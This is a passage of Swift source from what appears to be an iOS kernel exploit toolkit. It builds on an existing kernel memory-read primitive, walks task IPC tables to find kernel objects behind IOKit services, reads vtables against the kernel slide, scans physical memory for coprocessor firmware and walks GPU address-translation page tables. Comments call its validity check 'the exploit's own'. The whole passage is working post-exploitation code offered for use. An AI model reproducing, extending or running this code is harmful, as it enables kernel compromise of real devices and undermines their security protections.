                        for cand in cands where plausibleKernelVA(cand) {
                            let vp = ds_kreadptr(cand)
                            for (tag, exp) in expected where vp == exp {
                                emit(String(format: "KO: MATCH %@ off=0x%llx cand=0x%llx vp=0x%llx (%@)",
                                            name, off, cand, vp, tag))
                            }
                        }
                    }
                }
                if name == "AppleT8110DART" { scannedSio = true }
                _ = ioObjectRelease?(svc)
            }
            _ = ioObjectRelease?(iter)
        }
        emit("KO: done")
    }

    /// The handoff's ipc_port.ip_kobject=0x50 is wrong for xnu-12377
    /// (ip_kobject follows ipc_mqueue, much deeper). Scan the port's aligned
    /// pointer fields and print each candidate target's vptr; the field whose
    /// target has the DART/AppleSmartIO vtable is the real kobject.
    private func smartIOPortScan() {
        emit("PORT: start")
        guard loadIOKit() else { emit("PORT: no IOKit"); return }
        let names = ["AppleSmartIO", "AppleT8110DART"]
        for name in names {
            guard let m = name.withCString({ ioServiceMatching?($0) }),
                  let getServices = ioServiceGetMatchingServices else { continue }
            var iter: UInt32 = 0
            guard getServices(0, m, &iter) == 0 else { continue }
            var seen = 0
            while seen < 4 {
                let svc = ioIteratorNext?(iter) ?? 0
                if svc == 0 { break }
                seen += 1
                var pathBuf = [CChar](repeating: 0, count: 512)
                _ = "IOService".withCString { plane in
                    ioRegistryEntryGetPath?(svc, plane, &pathBuf)
                }
                let path = pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                if name == "AppleT8110DART" && !path.contains("dart-sio") {
                    _ = ioObjectRelease?(svc)
                    continue
                }
                let port = task_get_ipc_port_object(ds_get_our_task(), svc)
                emit(String(format: "PORT: %@ path=%@ port=0x%llx", name, path, port))
                if plausibleKernelVA(port) {
                    for off in stride(from: UInt64(0x40), through: 0x200, by: 8) {
                        let raw = kread64(port &+ off)
                        let cand = ds_kreadptr(port &+ off)
                        if plausibleKernelVA(cand) {
                            let vp = ds_kreadptr(cand)
                            emit(String(format: "PORT: +0x%llx raw=0x%llx cand=0x%llx vp=0x%llx",
                                        off, raw, cand, vp))
                        }
                    }
                }
                _ = ioObjectRelease?(svc)
            }
            _ = ioObjectRelease?(iter)
        }
        emit("PORT: done")
    }

    private func smartIODTClassProbe() {
        emit("DT: start")
        guard loadIOKit(), let fromPath = ioRegistryEntryFromPath else {
            emit("DT: no IOKit"); return
        }
        let paths = ["IODeviceTree:/arm-io/sio",
                     "IODeviceTree:/arm-io/sio/iop-sio-nub",
                     "IODeviceTree:/arm-io/sio/iop-sio-nub/sio-dma",
                     "IODeviceTree:/arm-io/dart-sio"]
        for p in paths {
            let e = p.withCString { fromPath(0, $0) }
            var cls = [CChar](repeating: 0, count: 128)
            if e != 0 { _ = ioObjectGetClass?(e, &cls) }
            let clsStr = cls.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
            emit(String(format: "DT: %@ entry=0x%x class=%@", p, e, clsStr))
            if e != 0 {
                var child: UInt32 = 0
                let r = "IOService".withCString { plane in
                    ioRegistryEntryGetChildEntry?(e, plane, &child)
                }
                if r == 0 && child != 0 {
                    var ccls = [CChar](repeating: 0, count: 128)
                    _ = ioObjectGetClass?(child, &ccls)
                    let cclsStr = ccls.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                    var cpath = [CChar](repeating: 0, count: 512)
                    _ = "IOService".withCString { plane in
                        ioRegistryEntryGetPath?(child, plane, &cpath)
                    }
                    let cpathStr = cpath.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                    emit("DT:   child class=\(cclsStr) path=\(cpathStr)")
                    _ = ioObjectRelease?(child)
                }
                _ = ioObjectRelease?(e)
            }
        }
        emit("DT: done")
    }

    private func smartIOAscRoute() {
        emit("ASC: start")
        guard loadIOKit() else { emit("ASC: no IOKit"); return }
        let classes: [(String, UInt64)] = [
            ("AppleASCWrapV6",     0xffff_fff0_07b3_2aa0),
            ("AppleASCWrapV6SISP", 0xffff_fff0_07b3_3300),
            ("AppleASCWrapV6SEP",  0xffff_fff0_07b3_3240),
        ]
        let slide = ds_get_kernel_slide()
        for (cls, unslid) in classes {
            guard let m = cls.withCString({ ioServiceMatching?($0) }),
                  let getServices = ioServiceGetMatchingServices else { continue }
            var iter: UInt32 = 0
            guard getServices(0, m, &iter) == 0 else { continue }
            var seen = 0
            while seen < 16 {
                let svc = ioIteratorNext?(iter) ?? 0
                if svc == 0 { break }
                seen += 1
                var pathBuf = [CChar](repeating: 0, count: 512)
                _ = "IOService".withCString { plane in
                    ioRegistryEntryGetPath?(svc, plane, &pathBuf)
                }
                let path = pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                let kobj = task_get_ipc_port_kobject(ds_get_our_task(), svc)
                emit(String(format: "ASC: %@ path=%@ kobj=0x%llx", cls, path, kobj))
                if plausibleKernelVA(kobj) {
                    let vptr = ds_kreadptr(kobj)
                    let expected = unslid &+ slide
                    emit(String(format: "ASC:   vptr=0x%llx expected=0x%llx %@",
                                vptr, expected, vptr == expected ? "MATCH" : "MISMATCH"))
                    if vptr == expected && path.lowercased().contains("sio") {
                        dumpWords(kobj, 0x1b0, label: "ASC.obj")
                        let regs = ds_kreadptr(kobj &+ 0x100)
                        emit(String(format: "ASC: regs(+0x100)=0x%llx", regs))
                        if plausibleKernelVA(regs) {
                            rawDumpWords(regs, 0x40, label: "ASC.regs")
                            for off in [UInt64(0x1b46d), 0x1f46d, 0x0] {
                                var buf = [UInt8](repeating: 0, count: 32)
                                buf.withUnsafeMutableBytes { raw in
                                    ds_kread(regs &+ off, raw.baseAddress!, 32)
                                }
                                let printable = buf.allSatisfy { $0 == 0 || (32...126).contains($0) }
                                if printable {
                                    let s = String(bytes: buf, encoding: .utf8) ?? ""
                                    emit("ASC: read +0x\(String(off, radix: 16)) = \"\(s)\"")
                                } else {
                                    let hexs = buf.map { String(format: "%02x", UInt32($0)) }.joined()
                                    emit("ASC: read +0x\(String(off, radix: 16)) = \(hexs)")
                                }
                            }
                        }
                        for off in [UInt64(0xb0), 0xb8, 0x138, 0x140] {
                            let p = ds_kreadptr(kobj &+ off)
                            emit(String(format: "ASC: +0x%llx=0x%llx", off, p))
                            if plausibleKernelVA(p) {
                                rawDumpWords(p, 0x40, label: "ASC.+\(off)")
                            }
                        }
                    }
                }
                _ = ioObjectRelease?(svc)
            }
            _ = ioObjectRelease?(iter)
            emit("ASC: \(cls) services=\(seen)")
        }
        emit("ASC: done")
    }

    /// Scan the kernel's DRAM alias for the ASCv6 firmware signature. The
    /// signature is the unique 32-byte string "MMU out of tables: %zu,%zu\0MMU p"
    /// at VA 0x1b46d in the firmware __TEXT; the two offsets cover a loader
    /// that maps either the segments only or the whole Mach-O.
    private func smartIOFirmwareScan() {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        let rt = kread64(K.uatPhysRangeGlobal &+ slide)
        guard isKernelPtr(rt) else { emit("FW: no range table"); return }
        var ranges: [PhysRange] = []
        var off = 0
        while off < 0x100 && ranges.count < 16 {
            let start = kread64(rt &+ UInt64(off))
            let virt = kread64(rt &+ UInt64(off + 8))
            let pages = UInt64(kread32(rt &+ UInt64(off + 0x10)))
            if start == 0 && virt == 0 && pages == 0 { break }
            if pages != 0 && pages < 0x100000 && start != 0 && isKernelPtr(virt) {
                ranges.append(PhysRange(start: start, virt: virt, pages: pages))
            }
            off += 0x18
        }
        guard let r = ranges.max(by: { $0.pages < $1.pages }) else {
            emit("FW: no ranges"); return
        }
        let sig: [UInt8] = [0x4d, 0x4d, 0x55, 0x20, 0x6f, 0x75, 0x74, 0x20,
                            0x6f, 0x66, 0x20, 0x74, 0x61, 0x62, 0x6c, 0x65,
                            0x73, 0x3a, 0x20, 0x25, 0x7a, 0x75, 0x2c, 0x25,
                            0x7a, 0x75, 0x00, 0x4d, 0x4d, 0x55, 0x20, 0x70]
        let span = r.pages << 14
        let limitPages = min(r.pages, 0x20000)  // first 2 GB
        var hits = 0
        var buf = [UInt8](repeating: 0, count: 32)
        let offsets: [UInt64] = [0x1b46d, 0x1f46d]
        for o in offsets {
            var i: UInt64 = 0
            while i < limitPages {
                let delta = i * 0x4000
                if delta &+ o &+ 32 > span { break }
                let va = r.virt &+ delta &+ o
                buf.withUnsafeMutableBytes { raw in
                    ds_kread(va, raw.baseAddress!, 32)
                }
                if buf.elementsEqual(sig) {
                    emit(String(format: "FW: SIGNATURE PA=0x%llx VA=0x%llx off=0x%llx base=0x%llx",
                                r.start &+ delta, va, o, r.start &+ delta &- o))
                    hits += 1
                }
                i += 1
            }
            if hits > 0 { break }
        }
        emit("FW: scan done hits=\(hits) pages=\(limitPages)")
    }

    private func expectedTranslator(_ slide: UInt64) -> UInt64 {
        (K.translatorVTable &+ slide) & K.ptrMask
    }

    private func dumpWords(_ addr: UInt64, _ len: Int, label: String) {
        guard plausibleKernelVA(addr) else { emit("\(label): not kernel"); return }
        var d = ""
        var off = 0
        while off < len {
            d += String(format: " %llx", kread64(addr &+ UInt64(off)))
            off += 8
        }
        emit("\(label):\(d)")
    }

    private func dumpIOUAT(_ o: UInt64) {
        let ppl = ds_kreadptr(o &+ K.iouatOffPPLState)
        let lock = ds_kreadptr(o &+ K.iouatOffLock)
        let flags = UInt64(kread8(o &+ K.iouatOffFlags))
        let fwbuf = ds_kreadptr(o &+ K.iouatOffFwBuf)
        let p548 = ds_kreadptr(o &+ K.iouatOffReleaseArr)
        let p550 = ds_kreadptr(o &+ K.iouatOffPPLObj)
        let p558 = ds_kreadptr(o &+ K.iouatOffAux)
        let p560 = ds_kreadptr(o &+ K.iouatOffCtx)
        emit(String(format: "IOUAT: ppl(+0x20)=0x%llx lock(+0x28)=0x%llx flags(+0x30)=%llu fwbuf(+0x38)=0x%llx",
                    ppl, lock, flags, fwbuf))
        emit(String(format: "IOUAT: +0x548=0x%llx +0x550=0x%llx +0x558=0x%llx +0x560=0x%llx",
                    p548, p550, p558, p560))
        if isKernelPtr(ppl) { dumpWords(ppl, 0x60, label: "IOUAT.ppl") }
        if isKernelPtr(p550) { dumpWords(p550, 0x60, label: "IOUAT.550") }
        if isKernelPtr(p560) { dumpWords(p560, 0x60, label: "IOUAT.560") }
    }

    private func diagnosticTargeted() {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        let expected = (K.translatorVTable &+ slide) & K.ptrMask
        guard loadIOKit(), let m = "AGXAccelerator".withCString({ ioServiceMatching?($0) }) else {
            emit("DIAG: IOKit unavailable")
            return
        }
        let service = ioServiceGetMatchingService?(0, m) ?? 0
        emit(String(format: "DIAG: service=0x%x expected=0x%llx", service, expected))
        emit(String(format: "DIAG: runtime offsets itk=0x%x is_table=0x%x ie_obj=0x%x ip_kobj=0x%x size=0x%x",
                    off_task_itk_space, off_ipc_space_is_table, off_ipc_entry_ie_object,
                    off_ipc_port_ip_kobject, sizeof_ipc_entry))
        guard service != 0 else { return }
        let task = ds_get_our_task()
        guard isKernelPtr(task) else { emit("DIAG: bad task"); return }
        // Guarded authoritative IPC walk (same logic as rc_task_get_ipc_port_object).
        guard off_task_itk_space != 0, off_ipc_space_is_table != 0,
              off_ipc_entry_ie_object >= 0, off_ipc_port_ip_kobject != 0,
              sizeof_ipc_entry != 0 else { emit("DIAG: offsets not initialized"); return }
        let itk = ds_kreadptr(task &+ UInt64(off_task_itk_space))
        emit(String(format: "DIAG: itk_space(task+0x%x)=0x%llx", off_task_itk_space, itk))
        guard isKernelPtr(itk) else { emit("DIAG: itk_space not kernel"); return }
        let table = ds_kreadsmrptr(itk &+ UInt64(off_ipc_space_is_table))
        emit(String(format: "DIAG: table(smr)=0x%llx", table))
        guard isKernelOrSMRPtr(table) else { emit("DIAG: table not kernel/smr"); return }
        let entry = table &+ UInt64(sizeof_ipc_entry) &* UInt64(service >> 8)
        emit(String(format: "DIAG: entry=0x%llx", entry))
        guard isKernelOrSMRPtr(entry) else { emit("DIAG: entry not kernel/smr"); return }
        let object = ds_kreadptr(entry &+ UInt64(off_ipc_entry_ie_object))
        emit(String(format: "DIAG: object(ie_object)=0x%llx", object))
        guard isKernelPtr(object) else { emit("DIAG: object not kernel"); return }
        let kobj = ds_kreadptr(object &+ UInt64(off_ipc_port_ip_kobject))
        emit(String(format: "DIAG: kobj(ip_kobject)=0x%llx", kobj))
        guard isKernelPtr(kobj) else { emit("DIAG: kobj not kernel"); return }
        let holder = canonicalize(kread64(kobj &+ K.acceleratorHolderOff))
        emit(String(format: "DIAG: holder(+0x2e8)=0x%llx", holder))
        dumpObject(kobj, label: "kobj")
        // Dump the accelerator region around +0x2e8 and scan its AGX sub-objects.
        var d2 = ""
        var k2: UInt64 = 0x280
        while k2 <= 0x340 {
            d2 += String(format: " %llx", kread64(kobj &+ k2))
            k2 += 8
        }
        emit("kobj[0x280..0x340]:\(d2)")
        for (label, sub) in [("kobj", kobj),
                             ("kobj+0x10", canonicalize(kread64(kobj &+ 0x10))),
                             ("kobj+0x38", canonicalize(kread64(kobj &+ 0x38))),
                             ("kobj+0x60", canonicalize(kread64(kobj &+ 0x60))),
                             ("kobj+0x2e8", holder)] {
            if let t = scanTranslator(sub, expected: expected, label: label) {
                emit(String(format: "DIAG: TRANSLATOR=0x%llx", t))
                return
            }
        }
        if isKernelPtr(holder) {
            dumpObject(holder, label: "holder")
            let inner = canonicalize(kread64(holder &+ K.holderTranslatorOff))
            if let t = validateTranslator(inner, expected: expected, label: "holder+0x18") {
                emit(String(format: "DIAG: TRANSLATOR=0x%llx", t))
                return
            }
        }
        if let t = scanTranslator(kobj, expected: expected, label: "kobj") {
            emit(String(format: "DIAG: TRANSLATOR=0x%llx", t))
            return
        }
        if let t = scanTranslator(holder, expected: expected, label: "holder") {
            emit(String(format: "DIAG: TRANSLATOR=0x%llx", t))
            return
        }
        if let t = validateTranslator(kobj, expected: expected, label: "kobj") {
            emit(String(format: "DIAG: TRANSLATOR=0x%llx", t))
            return
        }
    }

    private func dumpObject(_ obj: UInt64, label: String) {
        guard isKernelPtr(obj) else { emit("\(label): not kernel"); return }
        var d = ""
        var k: UInt64 = 0
        while k < 0x80 {
            d += String(format: " %llx", kread64(obj &+ k))
            k += 8
        }
        emit("\(label)[0..0x80]:\(d)")
    }

    private func scanTranslator(_ obj: UInt64, expected: UInt64, label: String) -> UInt64? {
        guard isKernelPtr(obj) else { return nil }
        var off: UInt64 = 0
        while off < 0x100 {
            let p = ds_kreadptr(obj &+ off)
            if isKernelPtr(p) {
                let raw = kread64(p)
                let masked = raw & K.ptrMask
                if masked == expected {
                    emit(String(format: "%@+0x%llx -> translator 0x%llx", label, off, p))
                    return p
                }
            }
            off += 8
        }
        return nil
    }

    private func locateViaIOKit(expected: UInt64) -> UInt64? {
        guard loadIOKit() else {
            emit("IOKit: unavailable")
            return nil
        }
        let names = ["AGXAccelerator", "AGXG15Device", "AGXDevice", "IOGPU"]
        for name in names {
            guard let matching = name.withCString({ ioServiceMatching?($0) }) else {
                continue
            }
            let service = ioServiceGetMatchingService?(0, matching) ?? 0
            emit(String(format: "IOKit %@: service=0x%x", name, service))
            guard service != 0 else { continue }
            if let t = resolveService(name: name, service: service, expected: expected) {
                return t
            }
        }
        return nil
    }

    /// Resolve a service port to its ipc_entry using the kernel's own
    /// generation invariant, then walk the port's kobject candidate fields.
    private func resolveService(name: String, service: UInt32, expected: UInt64) -> UInt64? {
        let task = ds_get_our_task()
        guard isKernelPtr(task) else {
            emit("\(name): bad task")
            return nil
        }
        let index = UInt64(service >> 8)
        let gen = (UInt32(service & 0xff) << 24)
        let expectedGen = (gen & 0xfc000000) | 0x03000000
        emit(String(format: "%@: task=0x%llx index=0x%llx expectedGen=0x%x",
                    name, task, index, expectedGen))

        var spaceOff: UInt64 = 0x2f0
        while spaceOff <= 0x340 {
            let space = canonicalize(kread64(task &+ spaceOff))
            if checkIPCSpace(space, task: task) != nil {
                emit(String(format: "%@: candidate space=0x%llx at task+0x%llx",
                            name, space, spaceOff))
                for toff in [UInt64(0x48), 0x40, 0x50] {
                    let table = canonicalize(kread64(space &+ toff)) & ~0x7
                    guard isKernelPtr(table),
                          !(table >= space && table < space &+ 0x400) else { continue }
                    let t0 = canonicalize(kread64(table))
                    let entryBase = canonicalize(kread64(table &+ 8)) & ~0x7
                    emit(String(format: "%@: table(space+0x%llx)=0x%llx t0=0x%llx base=0x%llx",
                                name, toff, table, t0, entryBase))
                    // The real table header points back at space+0x40.
                    guard t0 == (space &+ 0x40) else { continue }
                    var bases: [UInt64] = [table]
                    if isKernelPtr(entryBase) && entryBase != table {
                        bases.append(entryBase)
                    }
                    for eb in bases {
                        for stride in [UInt64(sizeof_ipc_entry), 0x20] {
                            var baseOff: UInt64 = 0
                            while baseOff <= 0x80 {
                                let entry = eb &+ baseOff &+ index &* stride
                                let bits = kread32(entry &+ 8)
                                let bitsGen = (bits & 0xfc000000) | 0x03000000
                                if bitsGen == expectedGen && (bits & 0x001f0000) != 0 {
                                    emit(String(format: "%@: ENTRY spaceOff=0x%llx tableOff=0x%llx eb=0x%llx stride=0x%llx baseOff=0x%llx entry=0x%llx bits=0x%x",
                                                name, spaceOff, toff, eb, stride, baseOff, entry, bits))
                                    let port = canonicalize(kread64(entry)) & ~0x7
                                    if let t = resolvePortObject(port, expected: expected, label: name) {
                                        return t
                                    }
                                }
                                baseOff += 8
                            }
                        }
                    }
                }
            }
            spaceOff += 8
        }
        emit("\(name): no entry matching generation 0x\(String(expectedGen, radix: 16))")
        return nil
    }

    /// ipc_space self-references its task and has a separate is_table at +0x48.
    private func checkIPCSpace(_ space: UInt64, task: UInt64) -> UInt64? {
        guard isKernelPtr(space) else { return nil }
        // ipc_space layout: is_table at +0x48, is_task immediately after at +0x50.
        guard canonicalize(kread64(space &+ 0x50)) == task else { return nil }
        let table = canonicalize(kread64(space &+ UInt64(off_ipc_space_is_table))) & ~0x7
        guard isKernelPtr(table), !(table >= space && table < space &+ 0x400) else {
            return nil
        }
        return space
    }

    /// The ipc_entry points at an ipc_port; try the handful of kobject offsets
    /// and require the target to validate as AGXUnifiedAddressTranslator.
    private func resolvePortObject(_ port: UInt64, expected: UInt64, label: String) -> UInt64? {
        guard isKernelPtr(port) else { return nil }
        var off: UInt64 = 0x40
        while off <= 0x78 {
            let kp = canonicalize(kread64(port &+ off)) & ~0x7
            if isKernelPtr(kp) {
                emit(String(format: "%@: port+0x%llx -> 0x%llx", label, off, kp))
                let holder = canonicalize(kread64(kp &+ K.acceleratorHolderOff))
                if isKernelPtr(holder) {
                    let inner = canonicalize(kread64(holder &+ K.holderTranslatorOff))
                    if let t = validateTranslator(inner, expected: expected,
                                                  label: "\(label) holder+0x18") {
                        return t
                    }
                }
                if let t = validateTranslator(kp, expected: expected, label: "\(label) kobj") {
                    return t
                }
            }
            off += 8
        }
        return nil
    }

    /// Strip a PAC/SMR signature and sign-extend the 48-bit address. Kernel
    /// VAs have bit 47 set, so this restores 0xfffffff0... canonical form.
    private func canonicalize(_ value: UInt64) -> UInt64 {
        let low = value & 0x0000_ffff_ffff_ffff
        if low == 0 { return 0 }
        return (low & 0x0000_8000_0000_0000) != 0
            ? (low | 0xffff_0000_0000_0000)
            : low
    }

    /// An ipc_space self-references its task and has a valid is_table at +0x48.
    private func validateIPCSpace(_ space: UInt64, task: UInt64) -> UInt64? {
        guard isKernelPtr(space) else { return nil }
        var selfRef = false
        var k: UInt64 = 0
        while k < 0x100 {
            if canonicalize(kread64(space &+ k)) == task {
                selfRef = true
                break
            }
            k += 8
        }
        guard selfRef else { return nil }
        let table = canonicalize(kread64(space &+ UInt64(off_ipc_space_is_table))) & ~0x7
        guard isKernelPtr(table) else { return nil }
        return table
    }

    private func loadIOKit() -> Bool {
        if ioServiceMatching != nil { return true }
        guard let handle = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW) else {
            let err = dlerror().map { String(cString: $0) } ?? "unknown"
            emit("IOKit: dlopen failed (\(err))")
            return false
        }
        guard let m = dlsym(handle, "IOServiceMatching"),
              let g = dlsym(handle, "IOServiceGetMatchingService") else {
            emit("IOKit: dlsym failed")
            _ = dlclose(handle)
            return false
        }
        iokitHandle = handle
        ioServiceMatching = unsafeBitCast(m, to: IOServiceMatchingFn.self)
        ioServiceGetMatchingService = unsafeBitCast(g, to: IOServiceGetMatchingServiceFn.self)
        if let s = dlsym(handle, "IOServiceGetMatchingServices") {
            ioServiceGetMatchingServices = unsafeBitCast(s, to: IOServiceGetMatchingServicesFn.self)
        }
        if let n = dlsym(handle, "IOIteratorNext") {
            ioIteratorNext = unsafeBitCast(n, to: IOIteratorNextFn.self)
        }
        if let r = dlsym(handle, "IOObjectRelease") {
            ioObjectRelease = unsafeBitCast(r, to: IOObjectReleaseFn.self)
        }
        if let nm = dlsym(handle, "IORegistryEntryGetName") {
            ioRegistryEntryGetName = unsafeBitCast(nm, to: IORegistryEntryGetNameFn.self)
        }
        if let gp = dlsym(handle, "IORegistryEntryGetPath") {
            ioRegistryEntryGetPath = unsafeBitCast(gp, to: IORegistryEntryGetPathFn.self)
        }
        if let fp = dlsym(handle, "IORegistryEntryFromPath") {
            ioRegistryEntryFromPath = unsafeBitCast(fp, to: IORegistryEntryFromPathFn.self)
        }
        if let gc = dlsym(handle, "IOObjectGetClass") {
            ioObjectGetClass = unsafeBitCast(gc, to: IOObjectGetClassFn.self)
        }
        if let ce = dlsym(handle, "IORegistryEntryGetChildEntry") {
            ioRegistryEntryGetChildEntry = unsafeBitCast(ce, to: IORegistryEntryGetChildEntryFn.self)
        }
        if let so = dlsym(handle, "IOServiceOpen") {
            ioServiceOpen = unsafeBitCast(so, to: IOServiceOpenFn.self)
        }
        if let cm = dlsym(handle, "IOConnectCallScalarMethod") {
            ioConnectCallScalarMethod = unsafeBitCast(cm, to: IOConnectCallScalarMethodFn.self)
        }
        if let sc = dlsym(handle, "IOServiceClose") {
            ioServiceClose = unsafeBitCast(sc, to: IOServiceCloseFn.self)
        }
        return true
    }

    private func loadMachPortKobject() -> Bool {
        if machPortKobject != nil { return true }
        guard let handle = dlopen("/usr/lib/libSystem.B.dylib", RTLD_NOW) else {
            return false
        }
        guard let sym = dlsym(handle, "mach_port_kobject") else {
            emit("mach_port_kobject: symbol not found")
            return false
        }
        machPortKobject = unsafeBitCast(sym, to: MachPortKobjectFn.self)
        return true
    }

    // MARK: - kernel read / walk

    private func kread64(_ address: UInt64) -> UInt64 {
        ds_kread64(address)
    }

    private func kread32(_ address: UInt64) -> UInt32 {
        ds_kread32(address)
    }

    private func kread8(_ address: UInt64) -> UInt8 {
        ds_kread8(address)
    }

    private func isKernelOrSMRPtr(_ value: UInt64) -> Bool {
        if value == 0 { return false }
        if isKernelPtr(value) { return true }
        return (value & 0xffff_0000_0000_0000) == 0xffff_0000_0000_0000
    }

    private func isKernelPtr(_ value: UInt64) -> Bool {
        // Transplant: the exploit's own validity predicate.
        return ds_isvalid(value)
    }

    /// Structural kernel-VA test that does not depend on `ds_isvalid` (which
    /// accepts addresses in the unmapped 0xffffffc... gap on this build).
    /// The panic zone map starts at ~0xffffffdc..., so use 0xffffffd8... as a
    /// conservative floor; require 8-byte alignment.
    private func plausibleKernelVA(_ value: UInt64) -> Bool {
        (value & 0x7) == 0 &&
            value >= 0xffff_ffd8_0000_0000 &&
            value < 0xffff_ffff_ffff_ffff
    }

    private func rawDumpWords(_ addr: UInt64, _ len: Int, label: String) {
        var d = ""
        var off = 0
        while off < len {
            d += String(format: " %llx", ds_kread64(addr &+ UInt64(off)))
            off += 8
        }
        emit("\(label):\(d)")
    }

    private func hex(_ value: UInt64) -> String {
        String(format: "0x%llx", value)
    }

    private func walk(_ tag: String, translator: UInt64, va: UInt64) -> PTEInfo? {
        var info = PTEInfo()
        info.va = va
        info.ttbr = (va >> 39) & 1
        info.pc = (va >> 36) & 7
        info.pd = (va >> 25) & 0x7ff
        info.pt = (va >> 14) & 0x7ff
        info.entry = translator &+ K.gartOff &+ (info.ttbr &* K.gartStride)
        emit(String(format: "%@: va=%@ off=%@ ttbr=%llu pc=%llu pd=%llu pt=%llu",
                    tag, hex(va), hex(va & K.pageMask),
                    info.ttbr, info.pc, info.pd, info.pt))
        emit(String(format: "%@: entry=%@", tag, hex(info.entry)))

        info.l1ptr = kread64(info.entry &+ K.l1Off)
        guard isKernelPtr(info.l1ptr) else {
            emit(String(format: "%@: ABORT l1ptr=%@ not canonical", tag, hex(info.l1ptr)))
            return nil
        }
        info.l1e = kread64(info.l1ptr &+ (info.pc &* 8))
        emit(String(format: "%@: l1=%@ l1[pc]=%@", tag, hex(info.l1ptr), hex(info.l1e)))
        guard (info.l1e & 1) != 0 else {
            emit(String(format: "%@: ABORT L1[%llu] invalid", tag, info.pc))
            return nil
        }

        info.l2ptrs = kread64(info.entry &+ K.l2PtrsOff)
        guard isKernelPtr(info.l2ptrs) else {
            emit(String(format: "%@: ABORT l2ptrs=%@ not canonical", tag, hex(info.l2ptrs)))
            return nil
        }
        info.l2 = kread64(info.l2ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l2) else {
            emit(String(format: "%@: ABORT l2=%@ not canonical", tag, hex(info.l2)))
            return nil
        }
        info.l2e = kread64(info.l2 &+ (info.pd &* 8))
        emit(String(format: "%@: l2ptrs=%@ l2=%@ l2[pd]=%@",
                    tag, hex(info.l2ptrs), hex(info.l2), hex(info.l2e)))
        guard (info.l2e & 1) != 0 else {
            emit(String(format: "%@: ABORT L2[%llu] invalid", tag, info.pd))
            return nil
        }

        info.l3ptrs = kread64(info.entry &+ K.l3PtrsOff)
        guard isKernelPtr(info.l3ptrs) else {
            emit(String(format: "%@: ABORT l3ptrs=%@ not canonical", tag, hex(info.l3ptrs)))
            return nil
        }
        info.l3tab = kread64(info.l3ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l3tab) else {
            emit(String(format: "%@: ABORT l3tab=%@ not canonical", tag, hex(info.l3tab)))
            return nil
        }
        info.l3 = kread64(info.l3tab &+ (info.pd &* 8))
        guard isKernelPtr(info.l3) else {
            emit(String(format: "%@: ABORT l3=%@ not canonical", tag, hex(info.l3)))
            return nil
        }
        info.pte = kread64(info.l3 &+ (info.pt &* 8))
        info.dummy = kread64(translator &+ K.dummyPTEOff)

        emit(String(format: "%@: l3ptrs=%@ l3tab=%@ l3=%@", tag,
                    hex(info.l3ptrs), hex(info.l3tab), hex(info.l3)))
        emit(String(format: "%@: pte=%@ dummy=%@ valid=%u mapped=%@",
                    tag, hex(info.pte), hex(info.dummy),
                    info.valid ? 1 : 0, info.mapped ? "yes" : "no"))
        emit(String(format: "%@: outPA=%@ aligned=%u plausible=%u (pte&nonmask=%@)",
                    tag, hex(info.outPA), info.aligned ? 1 : 0, info.plausible ? 1 : 0,
                    hex(info.pte & 0xffff_fc00_0000_3fff)))
        return info
    }
}
